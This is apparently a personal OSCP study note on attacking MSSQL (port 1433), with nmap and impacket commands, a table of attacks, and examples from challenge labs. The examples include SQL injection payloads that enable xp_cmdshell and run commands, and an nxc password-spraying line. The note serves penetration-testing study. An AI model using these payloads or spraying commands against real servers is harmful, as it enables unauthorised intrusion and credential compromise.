# MSSQL — 1433

## Goal

Version, databases, users, hashes, command execution. `sa` with a weak password is loot, not a detail.

## Enumeration

### Footprinting

```shell
nmap <ip> -p 1433 -sV -sC
nmap <ip> -p 1433 --script ms-sql*        # all mssql scripts
nmap <ip> -p 1433 --script ms-sql-info,ms-sql-empty-password,ms-sql-ntlm-info -sV
```

### Interact

```shell
impacket-mssqlclient <domain>/<user>:<pass>@<ip> -windows-auth
impacket-mssqlclient sa:'<pass>'@<ip>
mssql-cli -S <ip> -U <user> -P <pass>
```

```sql
select @@version;                  -- version and OS
select name from sys.databases;    -- databases
select * from sys.server_principals; -- logins
```

> Other clients: SQL Server PowerShell, HeidiSQL, SQLPro.

### Local configuration (after foothold)

```shell
cat /var/opt/mssql/mssql.conf      # Linux
```

## Attacks

Full list with commands: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/1433 MSSQL/MSSQL Attacks|MSSQL Attacks]].

| # | Attack | Dedicated note |
|---|--------|----------------|
| 1 | Default / empty `sa` password | — |
| 2 | Password spraying | [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index\|Password Attacks]] |
| 3 | `xp_cmdshell` → RCE | — |
| 4 | Hash dump | — |

## Dangerous Settings

```shell
# Clients not using encryption
# Self-signed certificates when encryption is used
# Named pipes enabled
# Default user: sa
```

## Next

| Finding | Go to |
| --- | --- |
| `sa` access | `xp_cmdshell` → RCE |
| Hashes | crack, then reuse on SMB/WinRM |
| Linked servers | lateral movement |

## Seen in

- **EXTERNAL** (Challenge Lab 2 - Relia) — MSSQL on non-standard port **49965**, `Microsoft SQL Server 2019 15.00.2000.00 RTM`. Credentials needed; not yet exploited. [[OSCP/Challange Labs/Challange 2 - Relia/Penetration Test/External/192.168.X.248 EXTERNAL/Recon/Initial Access|Initial Access]]

  ```shell
  nmap <ip> -p 49965 -sV -sC
  ```

- **WEB02** (Challenge Lab 1 - MedTech) — `xp_cmdshell` reached through SQL injection, execution as `nt service\mssql$sqlexpress`. [[OSCP/Challange Labs/Challange 1 - MedTech/Information Gathering/External/192.168.X.121 WEB02/Initial Access - SQLi|Initial Access - SQLi]]

  ```sql
  ';EXEC sp_configure 'show advanced options', 1;--
  ';RECONFIGURE;--
  ';EXEC sp_configure 'xp_cmdshell', 1;--
  ';RECONFIGURE;--
  ';EXEC xp_cmdshell "whoami";--
  ```

- **Relia** (Challenge Lab 2) — MSSQL password spraying across the target list. [[OSCP/Challange Labs/Challange 2 - Relia/Penetration Test/External/Brute Force/Bruteforce|Bruteforce]]

  ```shell
  nxc mssql targets.txt -u users.txt -p pass.txt
  ```
